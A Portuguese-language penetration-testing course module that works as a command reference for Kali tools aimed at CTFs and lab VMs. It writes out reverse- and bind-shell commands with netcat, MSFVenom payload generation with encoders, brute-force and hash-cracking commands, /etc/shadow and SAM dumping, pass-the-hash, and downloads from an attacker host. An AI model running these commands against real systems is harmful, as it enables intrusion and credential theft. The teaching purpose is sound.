# Módulo 07 — Ferramentas de Pentest

> Este módulo é um guia de referência das ferramentas mais usadas em penetration testing. Aprenda a usar cada uma com profundidade, não só copiar comandos.

---

## Objetivo do Módulo

Ao final deste módulo, você será capaz de:

- Realizar varreduras completas com Nmap
- Usar o Metasploit Framework do zero ao avançado
- Executar ataques de força bruta com Hydra
- Quebrar senhas com John the Ripper e Hashcat
- Fazer enumeração web com Gobuster e FFuf
- Usar Netcat, Burp Suite e outras ferramentas do arsenal do Kali

---

## Arsenal Completo

| Ferramenta | Categoria | Fase do Pentest |
|-----------|----------|----------------|
| Nmap | Varredura e enumeração | Reconhecimento |
| Nikto | Varredura web | Reconhecimento |
| Gobuster / FFuf | Enumeração de diretórios | Reconhecimento |
| Dirb | Enumeração de diretórios | Reconhecimento |
| Enum4Linux | Enumeração SMB | Reconhecimento |
| Metasploit | Framework de exploração | Exploração |
| MSFVenom | Geração de payloads | Exploração |
| Netcat | Shell e conexões | Exploração / Pós-exploração |
| Socat | Relay e shell estável | Exploração / Pós-exploração |
| Hydra | Força bruta de serviços | Exploração |
| Medusa | Força bruta de serviços | Exploração |
| John the Ripper | Quebra de senhas | Pós-exploração |
| Hashcat | Quebra de senhas (GPU) | Pós-exploração |
| Burp Suite | Proxy web | Web hacking |
| SQLMap | SQL Injection | Web hacking |
| LinPEAS / WinPEAS | Escalação de privilégios | Pós-exploração |
| Impacket | Ferramentas Active Directory | Pós-exploração |
| Mimikatz | Dump de credenciais Windows | Pós-exploração |
| Wireshark | Análise de tráfego | Reconhecimento / Análise |
| Tcpdump | Captura de tráfego (CLI) | Reconhecimento / Análise |
| CrackMapExec | Auditing de redes Windows | Todos |
| BloodHound | Active Directory | Reconhecimento |

---

## Ferramentas em Detalhe

### 1. Nmap — O Mapa da Rede

Nmap (Network Mapper) é a ferramenta de varredura de rede mais usada no mundo.

```bash
# Varredura básica de host
nmap 192.168.1.10

# Varredura de sub-rede completa
nmap 192.168.1.0/24

# Descoberta de hosts (sem varredura de portas)
nmap -sn 192.168.1.0/24

# Varredura de portas específicas
nmap -p 22,80,443,8080 192.168.1.10

# Todas as 65535 portas (lento, mas completo)
nmap -p- 192.168.1.10

# Portas abertas apenas
nmap --open 192.168.1.10

# Detecção de serviços e versões
nmap -sV 192.168.1.10

# Detecção de SO
nmap -O 192.168.1.10

# Scripts padrão (equivale a -sC)
nmap --script=default 192.168.1.10

# COMBO COMPLETO (o mais usado em CTF e pentest)
nmap -sC -sV -p- --open -oN resultado.txt 192.168.1.10

# Varredura UDP
nmap -sU --top-ports 100 192.168.1.10

# Furtivo (SYN scan — requer root)
nmap -sS 192.168.1.10

# Bypass de firewall
nmap -f 192.168.1.10                    # Fragmentação de pacotes
nmap -D RND:10 192.168.1.10             # Decoy (IPs falsos)
nmap --scan-delay 500ms 192.168.1.10    # Lento para IDS

# Scripts específicos
nmap --script=smb-vuln-ms17-010 192.168.1.10   # EternalBlue
nmap --script=http-enum 192.168.1.10            # Enumera dirs web
nmap --script=ftp-anon 192.168.1.10             # FTP anônimo
nmap --script=ssh-brute --script-args userdb=users.txt,passdb=senhas.txt 192.168.1.10

# Saída em múltiplos formatos
nmap -sC -sV -oA scan_completo 192.168.1.10
# Gera: scan_completo.nmap, scan_completo.xml, scan_completo.gnmap
```

**Tipos de Varredura por Resultado:**
```
Porta ABERTA    → SYN-ACK recebido
Porta FECHADA   → RST recebido
Porta FILTRADA  → Sem resposta (firewall)
```

---

### 2. Metasploit Framework

```bash
# Iniciar
msfconsole

# Atualizar
msfupdate

# Buscar
search ms17-010
search type:exploit platform:linux rank:excellent

# Usar
use exploit/windows/smb/ms17_010_eternalblue
info                    # Detalhes do módulo
show options            # Opções necessárias
show payloads           # Payloads compatíveis

# Configurar
set RHOSTS 192.168.1.10
set RPORT 445
set LHOST 192.168.1.5
set LPORT 4444
set PAYLOAD windows/x64/meterpreter/reverse_tcp

# Executar
run
check      # Verifica se o alvo é vulnerável sem explorar

# Sessões
sessions -l             # Listar sessões abertas
sessions -i 1           # Interagir com sessão 1
sessions -k 1           # Matar sessão 1

# Listener (para shells manuais)
use exploit/multi/handler
set PAYLOAD linux/x86/shell_reverse_tcp
set LHOST 0.0.0.0
set LPORT 4444
run -j                  # Em background
```

---

### 3. MSFVenom — Geração de Payloads

```bash
# Listar payloads
msfvenom -l payloads | grep linux
msfvenom -l payloads | grep windows

# Formatos disponíveis
msfvenom -l formats

# EXE Windows (reverse shell)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f exe -o shell.exe

# ELF Linux (reverse shell)
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f elf -o shell.elf

# PHP (upload em aplicação web)
msfvenom -p php/meterpreter/reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f raw -o shell.php

# ASP (IIS Windows)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f asp -o shell.asp

# Python
msfvenom -p cmd/unix/reverse_python LHOST=192.168.1.5 LPORT=4444 -f raw

# PowerShell (Windows sem gravar em disco)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f psh-reflection

# Com encoder (ofuscação básica)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.5 LPORT=4444 -e x64/xor_dynamic -i 5 -f exe -o shell_encoded.exe
```

---

### 4. Netcat (nc) — O Canivete Suíço

```bash
# Ouvir conexão (listener)
nc -lvnp 4444
# -l = listen, -v = verbose, -n = no DNS, -p = porta

# Conectar a um host
nc 192.168.1.10 80

# Transferir arquivos
# Receptor:
nc -lvnp 4444 > arquivo_recebido.txt
# Emissor:
nc 192.168.1.10 4444 < arquivo.txt

# Chat simples
# Terminal A: nc -lvnp 4444
# Terminal B: nc 192.168.1.5 4444

# Bind shell (abre shell no alvo para você conectar)
nc -lvnp 4444 -e /bin/bash           # No alvo
nc 192.168.1.10 4444                 # No atacante

# Reverse shell
nc -lvnp 4444                        # No atacante (listener)
nc -e /bin/bash 192.168.1.5 4444    # No alvo

# Port scanning básico
nc -zv 192.168.1.10 1-1024

# Banner grabbing
echo "" | nc -v 192.168.1.10 22
```

---

### 5. Hydra — Força Bruta de Serviços

```bash
# SSH
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.10
hydra -L usuarios.txt -P senhas.txt ssh://192.168.1.10

# FTP
hydra -l admin -P /usr/share/wordlists/rockyou.txt ftp://192.168.1.10

# HTTP POST (formulário de login)
hydra -l admin -P rockyou.txt 192.168.1.10 http-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials"

# HTTP GET com autenticação básica
hydra -l admin -P rockyou.txt http-get://192.168.1.10/admin

# SMB
hydra -l administrator -P rockyou.txt smb://192.168.1.10

# RDP
hydra -l administrator -P rockyou.txt rdp://192.168.1.10

# MySQL
hydra -l root -P rockyou.txt mysql://192.168.1.10

# Flags úteis
-t 4        # Threads (paralelo)
-V          # Verbose — mostra cada tentativa
-f          # Para ao encontrar
-o saida.txt # Salva resultados
-s 2222     # Porta customizada (para SSH na 2222)
```

---

### 6. John the Ripper — Quebra de Senhas

```bash
# Identificar o tipo de hash
john --list=formats | grep md5
hash-identifier "hash_aqui"

# Ataque de dicionário
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt

# Com regras (transforma palavras: senhas → Senhas123!, etc.)
john --wordlist=/usr/share/wordlists/rockyou.txt --rules hash.txt

# Brute force (mais lento)
john --incremental hash.txt

# Ver senhas encontradas
john --show hash.txt

# Para /etc/shadow (Linux)
unshadow /etc/passwd /etc/shadow > combined.txt
john combined.txt --wordlist=/usr/share/wordlists/rockyou.txt

# Zip com senha
zip2john arquivo.zip > zip_hash.txt
john zip_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt

# SSH privada com senha
ssh2john id_rsa > id_rsa_hash.txt
john id_rsa_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt

# PDF com senha
pdf2john documento.pdf > pdf_hash.txt
john pdf_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

---

### 7. Hashcat — Quebra com GPU

```bash
# Verificar modos
hashcat --help | grep -i "MD5"

# Modos mais usados
# -m 0    = MD5
# -m 100  = SHA1
# -m 1400 = SHA256
# -m 1800 = SHA512 crypt ($6$)
# -m 1000 = NTLM (Windows)
# -m 3200 = bcrypt
# -m 22000 = WPA2

# Tipos de ataque
# -a 0 = Dicionário
# -a 1 = Combinação
# -a 3 = Brute force/Mask
# -a 6 = Híbrido wordlist + mask

# Ataque de dicionário MD5
hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt

# Com regras
hashcat -m 0 -a 0 hash.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Brute force (mask - ?l=lowercase, ?u=upper, ?d=digit, ?s=special)
hashcat -m 0 -a 3 hash.txt ?a?a?a?a?a?a    # 6 chars quaisquer
hashcat -m 0 -a 3 hash.txt ?u?l?l?l?d?d    # Tipo: Admin12

# WPA2 (precisa do handshake)
hashcat -m 22000 -a 0 handshake.hc22000 rockyou.txt

# Ver resultados
hashcat -m 0 hash.txt --show
```

---

### 8. Gobuster e FFuf — Enumeração Web

```bash
# GOBUSTER
# Diretórios
gobuster dir -u http://192.168.1.10 -w /usr/share/wordlists/dirb/common.txt
gobuster dir -u http://192.168.1.10 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 -x php,html,txt

# Subdomínios DNS
gobuster dns -d alvo.com -w /usr/share/wordlists/dns/subdomains-top1million-5000.txt

# Virtual Hosts
gobuster vhost -u http://192.168.1.10 -w /usr/share/wordlists/dns/subdomains-top1million-5000.txt

# FFUF (mais rápido e flexível)
# Diretórios
ffuf -w /usr/share/wordlists/dirb/common.txt -u http://192.168.1.10/FUZZ

# Com extensões
ffuf -w /usr/share/wordlists/dirb/common.txt -u http://192.168.1.10/FUZZ -e .php,.txt,.bak

# Subdomínios
ffuf -w subdomains.txt -u http://FUZZ.alvo.com -H "Host: FUZZ.alvo.com"

# Parâmetros GET
ffuf -w params.txt -u http://192.168.1.10/page?FUZZ=valor

# Filtrar por tamanho (eliminar ruído)
ffuf -w wordlist.txt -u http://192.168.1.10/FUZZ -fs 1234    # Filtra respostas com tamanho 1234
ffuf -w wordlist.txt -u http://192.168.1.10/FUZZ -fc 404     # Filtra 404
```

---

### 9. Enum4Linux — Enumeração SMB/RPC

```bash
# Enumeração completa
enum4linux -a 192.168.1.10

# Específicos
enum4linux -U 192.168.1.10    # Usuários
enum4linux -S 192.168.1.10    # Shares
enum4linux -P 192.168.1.10    # Políticas de senha
enum4linux -G 192.168.1.10    # Grupos

# Com credenciais
enum4linux -u admin -p senha -a 192.168.1.10
```

---

### 10. Nikto — Scan de Vulnerabilidades Web

```bash
# Scan básico
nikto -h http://192.168.1.10

# Com porta
nikto -h http://192.168.1.10 -p 8080

# HTTPS
nikto -h https://192.168.1.10 -ssl

# Salvar resultado
nikto -h http://192.168.1.10 -o resultado.txt -Format txt
nikto -h http://192.168.1.10 -o resultado.html -Format html

# Evasão de IDS
nikto -h http://192.168.1.10 -evasion 1
```

---

### 11. CrackMapExec — Auditing de Redes Windows

```bash
# Ping sweep em SMB
crackmapexec smb 192.168.1.0/24

# Listar shares
crackmapexec smb 192.168.1.10 -u usuario -p senha --shares

# Enumerar usuários
crackmapexec smb 192.168.1.10 -u usuario -p senha --users

# Pass-the-Hash
crackmapexec smb 192.168.1.0/24 -u Administrator -H 'hash_ntlm'

# Executar comando
crackmapexec smb 192.168.1.10 -u Administrator -p senha -x "whoami"

# Dump de hashes (requer admin)
crackmapexec smb 192.168.1.10 -u Administrator -p senha --sam
```

---

### 12. Ferramentas de Wordlist

```bash
# Wordlists no Kali Linux
ls /usr/share/wordlists/
gunzip /usr/share/wordlists/rockyou.txt.gz    # Descompactar

# Principais wordlists
/usr/share/wordlists/rockyou.txt              # Senhas reais vazadas
/usr/share/wordlists/dirb/common.txt          # Diretórios web comuns
/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt  # Diretórios médio
/usr/share/seclists/                          # Precisa instalar

# Instalar SecLists (a melhor coleção)
sudo apt install seclists

# CeWL — gerar wordlist personalizada de um site
cewl http://alvo.com -d 3 -m 6 -w wordlist.txt
# -d = profundidade, -m = tamanho mínimo da palavra

# Crunch — gerar wordlist por padrão
crunch 6 8 abc123 -o wordlist.txt
crunch 8 8 -t @@@@1234 -o wordlist.txt    # ? = letra, @ = minúscula

# Cupp — wordlist personalizada (social engineering)
cupp -i    # Interativo — pergunta dados sobre a vítima
```

---

## Dicas de Uso

### Fluxo Típico de CTF
```
1. nmap -sC -sV -p- --open alvo
2. Enumerar serviços descobertos (smb, ftp, http, ssh)
3. gobuster / ffuf nos serviços web
4. Procurar exploits com searchsploit ou Google
5. Explorar → reverse shell
6. Escalar privilégios (linpeas / winpeas)
7. Capturar flag
```

### Transferir Ferramentas para o Alvo
```bash
# HTTP Server no Kali
python3 -m http.server 8000

# No alvo (Linux)
wget http://192.168.1.5:8000/linpeas.sh
curl http://192.168.1.5:8000/linpeas.sh -o linpeas.sh

# No alvo (Windows PowerShell)
Invoke-WebRequest -Uri http://192.168.1.5:8000/winpeas.exe -OutFile winpeas.exe
certutil -urlcache -f http://192.168.1.5:8000/winpeas.exe winpeas.exe
```

---

## Exercícios Práticos

- [ ] **Exercício 1:** Faça um scan completo do Metasploitable 2 com Nmap e documente todos os serviços encontrados
- [ ] **Exercício 2:** Use o Hydra para fazer brute force de SSH no Metasploitable 2 com a wordlist rockyou
- [ ] **Exercício 3:** Quebre os hashes do `/etc/shadow` de uma VM alvo com John the Ripper
- [ ] **Exercício 4:** Use Gobuster para enumerar diretórios do DVWA e encontre pelo menos 5 endpoints ocultos
- [ ] **Exercício 5:** Complete o room [**Metasploit**](https://tryhackme.com/room/metasploitintro) no TryHackMe
- [ ] **Exercício 6:** Monte o seu próprio "cheatsheet" pessoal com os comandos mais usados de cada ferramenta

---

## Checklist de Progresso

- [ ] Uso Nmap com múltiplos scripts e analiso os resultados
- [ ] Navego no Metasploit, busco e uso exploits corretamente
- [ ] Gero payloads com MSFVenom para diferentes plataformas
- [ ] Uso Hydra para força bruta em SSH, HTTP e outros serviços
- [ ] Quebro hashes com John e Hashcat usando wordlists e regras
- [ ] Faço enumeração de diretórios com Gobuster ou FFuf
- [ ] Uso Netcat para receber shells e transferir arquivos

---

## Recursos

| Recurso | Tipo | Link |
|--------|------|------|
| Kali Tools | Lista oficial | [kali.org/tools](https://www.kali.org/tools/) |
| SecLists | Wordlists | [github.com/danielmiessler/SecLists](https://github.com/danielmiessler/SecLists) |
| Metasploit Unleashed | Curso gratuito | [metasploit.help.rapid7.com](https://www.metasploit.help.rapid7.com) |
| ExploitDB | Banco de exploits | [exploit-db.com](https://www.exploit-db.com) |
| SearchSploit (CLI) | `searchsploit` no Kali | Já incluído no Kali |
| HackTricks | Cheatsheets completos | [book.hacktricks.xyz](https://book.hacktricks.xyz) |

---

**Módulo anterior:** [06 - Criptografia](../06-criptografia/README.md) | **Próximo módulo:** [08 - CTF](../08-ctf/README.md)
